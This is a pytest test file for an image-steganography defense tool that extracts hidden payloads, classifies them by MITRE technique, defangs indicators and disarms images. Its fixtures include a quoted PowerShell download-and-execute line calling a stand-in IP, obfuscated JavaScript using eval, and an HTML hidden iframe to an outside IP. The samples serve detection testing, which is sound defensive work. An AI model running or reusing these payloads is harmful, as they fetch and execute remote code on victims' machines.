"""
Payload extraction, static threat analysis and disarm (app/threat, POST /disarm).

Synthetic payloads only, embedded with the dataset's layout (64-bit big-endian length,
B,G,R, MSB-first from pixel (0,0)); nothing is executed. Real dataset images are used
where present (skipped otherwise).
"""

import base64
import io
import os
import zipfile

import numpy as np
import pytest
from fastapi.testclient import TestClient
from PIL import Image

from app.threat import threat_analysis
from app.threat.analyze import analyze_payload, classify_content, defang, unwrap
from app.threat.disarm import disarm_lsb, psnr, to_png_bytes
from app.threat.extract import extract_lsb_payload
from tests.test_sequential_lsb import ETH, SCRIPT, embed_sequential, textured_cover

PROJECT_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
TEST_DIR = os.path.join(PROJECT_ROOT, "dataset", "test", "test")
REAL_PS = os.path.join(TEST_DIR, "stego", "image_04002_ps_0.png")
REAL_COVER = os.path.join(TEST_DIR, "clean", "04001.png")

PS_DOWNLOADER = SCRIPT  # iex (new-object net.webclient).downloadstring('http://198.51.100.7/a.ps1') ...
JS_OBFUSCATED = (b"var k = unescape('%76%61%72%20%61%3d%31%3b%20%76%61%72');\n"
                 b"function run(s){ return eval(s); }\nrun(String.fromCharCode(97,61,49));\n"
                 b"document.write('ok');\n")
HTML_IFRAME = (b"<html><body><script>var a = 1; function f(){ return a; }</script>\n"
               b"<iframe src='http://203.0.113.9/x' width='0' height='0'></iframe></body></html>\n")
URL_PAYLOAD = b"http://203.0.113.25:8080/bins/x.sh\n"


def _stego(payload, cover=None):
    return embed_sequential(textured_cover() if cover is None else cover, payload)


# --- Extraction --------------------------------------------------------------------------

@pytest.mark.parametrize("payload", [ETH, PS_DOWNLOADER, URL_PAYLOAD])
def test_extracts_dataset_layout(payload):
    res = extract_lsb_payload(_stego(payload))
    assert res["found"] is True
    assert res["payload"] == payload
    assert res["declared_length"] == len(payload)
    assert res["layout"] == {"channel_order": "BGR", "bit_order": "msb_first", "header": "u64be",
                             "start_pixel": [0, 0]}
    assert res["last_row"] == (-(-(64 + 8 * len(payload)) // 3) - 1) // 128


def test_extracts_other_channel_order():
    res = extract_lsb_payload(embed_sequential(textured_cover(), PS_DOWNLOADER, order="RGB"))
    assert res["found"] and res["layout"]["channel_order"] == "RGB"


@pytest.mark.parametrize("cover", [textured_cover(), np.zeros((64, 64, 3), np.uint8),
                                   np.full((64, 64, 3), 255, np.uint8)],
                         ids=["textured", "black", "white"])
def test_clean_covers_yield_nothing(cover):
    res = extract_lsb_payload(cover)
    assert res["found"] is False and "reason" in res


def test_header_beyond_capacity_is_rejected():
    stego = _stego(PS_DOWNLOADER, cover=textured_cover(32, 32))  # fits
    assert extract_lsb_payload(stego)["found"]
    flat = stego.reshape(-1, 3)[:, (2, 1, 0)].reshape(-1).copy()
    flat[:64] = np.unpackbits(np.frombuffer((10 ** 6).to_bytes(8, "big"), np.uint8))  # 1 MB claim
    broken = stego.copy()
    broken[:, :, (2, 1, 0)] = ((stego[:, :, (2, 1, 0)].reshape(-1) & 0xFE) | flat).reshape(32, 32, 3)
    assert extract_lsb_payload(broken)["found"] is False


def test_non_text_payload_needs_opt_in():
    rng = np.random.default_rng(0)
    stego = _stego(rng.integers(0, 256, 200, dtype=np.uint8).tobytes())
    assert extract_lsb_payload(stego)["found"] is False
    assert extract_lsb_payload(stego, allow_framed_bytes=True)["accepted_as"] == "length_framed_bytes"


@pytest.mark.parametrize("bad", [np.zeros((8, 8, 3), np.float32), np.zeros((8, 8, 1, 1), np.uint8), "x"])
def test_extract_rejects_invalid_arrays(bad):
    with pytest.raises(ValueError):
        extract_lsb_payload(bad)


# --- Classification and capabilities -------------------------------------------------------

def test_powershell_downloader():
    a = analyze_payload(PS_DOWNLOADER)
    assert a["content_type"] == "powershell" and a["risk_level"] == "high"
    caps = {c["id"] for c in a["capabilities"]}
    assert {"download_and_transfer", "dynamic_code_execution"} <= caps
    ids = {t["id"] for t in a["attack_techniques"]}
    assert {"T1027.003", "T1059.001", "T1105"} <= ids
    assert "198[.]51[.]100[.]7" in a["indicators"]["ipv4"]
    assert all("http" not in u for u in a["indicators"]["urls"])  # defanged


def test_javascript_obfuscation():
    a = analyze_payload(JS_OBFUSCATED)
    assert a["content_type"] == "javascript"
    caps = {c["id"] for c in a["capabilities"]}
    assert {"obfuscation", "dynamic_code_execution"} <= caps
    assert a["risk_level"] == "high"


def test_html_with_hidden_iframe():
    a = analyze_payload(HTML_IFRAME)
    assert a["content_type"] == "html_javascript"
    assert "hidden_iframe" in {c["id"] for c in a["capabilities"]}
    assert "T1189" in {t["id"] for t in a["attack_techniques"]}


def test_js_that_writes_html_stays_javascript():
    text = "var a = 1; function w(){ document.write('<iframe src=x></iframe>'); }"
    assert classify_content(text)[0] == "javascript"


def test_powershell_wins_a_weak_tie():
    assert classify_content("function Get-X { New-Object Foo }")[0] == "powershell"


def test_wallet_and_url_payloads():
    eth = analyze_payload(ETH)
    assert eth["content_type"] == "crypto_address" and eth["risk_level"] == "medium"
    assert eth["indicators"]["crypto_addresses"] == [ETH.decode().strip().strip('"')]
    url = analyze_payload(URL_PAYLOAD)
    assert url["content_type"] == "url_or_ip" and url["risk_level"] == "medium"
    assert "T1071.001" in {t["id"] for t in url["attack_techniques"]}
    assert url["indicators"]["urls"] == ["hxxp[://]203[.]0[.]113[.]25:8080/bins/x[.]sh"]


def test_plain_text_is_low_never_safe():
    a = analyze_payload(b"Hello, this is an ordinary note without code.\n")
    assert a["content_type"] == "text" and a["risk_level"] == "low"


def test_random_bytes_are_opaque():
    a = analyze_payload(np.random.default_rng(1).integers(0, 256, 300, dtype=np.uint8).tobytes())
    assert a["content_type"] == "binary_opaque" and a["risk_level"] == "medium"


def test_no_payload_text_in_output():
    a = analyze_payload(PS_DOWNLOADER)
    flat = repr(a).lower()
    assert "downloadstring" not in flat and "new-object" not in flat


# --- Decoding layers ------------------------------------------------------------------------

def _zip(name, data, compress=zipfile.ZIP_DEFLATED):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compress) as zf:
        zf.writestr(name, data)
    return buf.getvalue()


def test_base64_layer():
    text, layers = unwrap(base64.b64encode(PS_DOWNLOADER))
    assert layers == ["base64"] and "downloadstring" in text.lower()
    assert analyze_payload(base64.b64encode(PS_DOWNLOADER))["content_type"] == "powershell"


def test_zip_as_hex_layer():
    data = _zip("payload.ps1", PS_DOWNLOADER).hex().encode()
    a = analyze_payload(data)
    assert a["decoding_layers"] == ["hex", "zip:payload.ps1"]
    assert a["content_type"] == "powershell"


def test_zip_bomb_entry_is_skipped():
    bomb = _zip("big.txt", b"A" * (1 << 20))  # ratio ~1000 > ZIP_MAX_RATIO
    a = analyze_payload(bomb)
    assert a["content_type"] == "binary_opaque"
    assert "zip:unreadable" in a["decoding_layers"]


def test_utf16_text():
    text, _ = unwrap("﻿<html><script>var a=1;</script></html>".encode("utf-16-le"))
    assert text.startswith("<html>")


def test_defang():
    assert defang("http://a.b.c/x") == "hxxp[://]a[.]b[.]c/x"
    assert defang("10.0.0.1") == "10[.]0[.]0[.]1"


# --- Response block ----------------------------------------------------------------------

def test_threat_block_found_and_not_found():
    block = threat_analysis(_stego(PS_DOWNLOADER))
    assert block["payload_found"] is True and block["content_type"] == "powershell"
    assert "payload" not in block["extraction"]  # bytes never leave the module
    assert len(block["extraction"]["sha256"]) == 64
    empty = threat_analysis(textured_cover())
    assert empty["payload_found"] is False and "not mean the image is safe" in empty["note"]
    jpeg = threat_analysis(_stego(PS_DOWNLOADER), is_jpeg=True)
    assert jpeg["applicable"] is False


# --- Disarm --------------------------------------------------------------------------------

def test_disarm_zero_removes_payload_with_high_psnr():
    stego = _stego(PS_DOWNLOADER)
    clean = disarm_lsb(stego)
    assert extract_lsb_payload(clean)["found"] is False
    assert int(np.abs(clean.astype(int) - stego.astype(int)).max()) <= 1
    assert not (clean & 1).any()
    assert psnr(stego, clean) > 50


def test_disarm_random_mode_and_validation():
    stego = _stego(ETH)
    out = disarm_lsb(stego, mode="random", seed=3)
    assert extract_lsb_payload(out)["found"] is False
    with pytest.raises(ValueError):
        disarm_lsb(stego, mode="blur")
    with pytest.raises(ValueError):
        disarm_lsb(stego[:, :, 0])


def test_png_output_has_no_metadata():
    png = to_png_bytes(np.zeros((4, 4, 3), np.uint8))
    img = Image.open(io.BytesIO(png))
    assert img.mode == "RGB" and not {"Software", "dpi"} & set(img.info)


# --- API -----------------------------------------------------------------------------------

@pytest.fixture(scope="module")
def client():
    from app.main import app
    return TestClient(app)


def _png(pixels):
    buf = io.BytesIO()
    Image.fromarray(pixels).save(buf, format="PNG")
    return buf.getvalue()


def test_analyze_response_has_threat_block(client):
    r = client.post("/analyze", files={"file": ("ps.png", _png(_stego(PS_DOWNLOADER)), "image/png")})
    assert r.status_code == 200
    t = r.json()["threat_analysis"]
    assert t["payload_found"] is True and t["content_type"] == "powershell"
    assert "downloadstring" not in r.text.lower()


def test_disarm_endpoint(client):
    r = client.post("/disarm", files={"file": ("ps.png", _png(_stego(PS_DOWNLOADER)), "image/png")})
    assert r.status_code == 200 and r.headers["content-type"] == "image/png"
    assert r.headers["x-stegoshield-payload-before"] == "framed-payload"
    assert float(r.headers["x-stegoshield-psnr-db"]) > 50
    assert r.headers["content-disposition"].startswith('attachment; filename="disarmed-')
    out = np.array(Image.open(io.BytesIO(r.content)))
    assert extract_lsb_payload(out)["found"] is False


@pytest.mark.parametrize("payload,ctype", [(b"not an image", "image/png"), (b"<svg/>", "image/svg+xml")])
def test_disarm_rejects_invalid_uploads(client, payload, ctype):
    r = client.post("/disarm", files={"file": ("x.png", payload, ctype)})
    assert r.status_code in (400, 415)


def test_report_has_section_without_payload_text(client):
    r = client.post("/report", files={"file": ("ps.png", _png(_stego(PS_DOWNLOADER)), "image/png")})
    assert r.status_code == 200
    html = r.text
    assert "Hidden payload analysis" in html and "T1105" in html
    assert "downloadstring" not in html.lower()
    assert "198[.]51[.]100[.]7" in html


@pytest.mark.skipif(not (os.path.isfile(REAL_PS) and os.path.isfile(REAL_COVER)),
                    reason="dataset test images not present")
def test_real_dataset_pair():
    ps = threat_analysis(np.array(Image.open(REAL_PS).convert("RGB")))
    assert ps["payload_found"] and ps["content_type"] == "powershell"
    cover = threat_analysis(np.array(Image.open(REAL_COVER).convert("RGB")))
    assert cover["payload_found"] is False


# --- Truncated and UTF-16BE payloads (fixes recorded in PROGRESS.md 2026-10-17) -----------

def _embed_raw(cover, header_length, body):
    """Like the embedder when the payload does not fit: header states the full length."""
    bits = np.unpackbits(np.frombuffer(header_length.to_bytes(8, "big") + body, np.uint8))
    flat = cover[:, :, (2, 1, 0)].reshape(-1).copy()
    n = min(bits.size, flat.size)
    flat[:n] = (flat[:n] & 0xFE) | bits[:n]
    out = cover.copy()
    out[:, :, (2, 1, 0)] = flat.reshape(cover.shape)
    return out


def test_truncated_text_payload_is_recovered_and_flagged():
    cover = textured_cover(32, 32)                     # capacity 376 bytes after the header
    body = (PS_DOWNLOADER * 20)[:2000]
    res = extract_lsb_payload(_embed_raw(cover, len(body), body))
    assert res["found"] and res["truncated"] is True
    assert res["declared_length"] == 2000 and res["recovered_length"] == 376


def test_truncated_claim_without_text_is_rejected():
    cover = textured_cover(32, 32)
    noise = np.random.default_rng(5).integers(0, 256, 2000, dtype=np.uint8).tobytes()
    assert extract_lsb_payload(_embed_raw(cover, 2000, noise))["found"] is False


def test_absurd_declared_length_is_rejected():
    cover = textured_cover(32, 32)
    assert extract_lsb_payload(_embed_raw(cover, 1 << 40, PS_DOWNLOADER))["found"] is False


def test_utf16_big_endian_payload():
    text = "<html><script>var a = 1; function f(){ return a; }</script></html>"
    res = extract_lsb_payload(_stego(text.encode("utf-16-be")))
    assert res["found"] and res["accepted_as"] == "utf16_text"
    assert analyze_payload(text.encode("utf-16-be"))["content_type"] == "html_javascript"
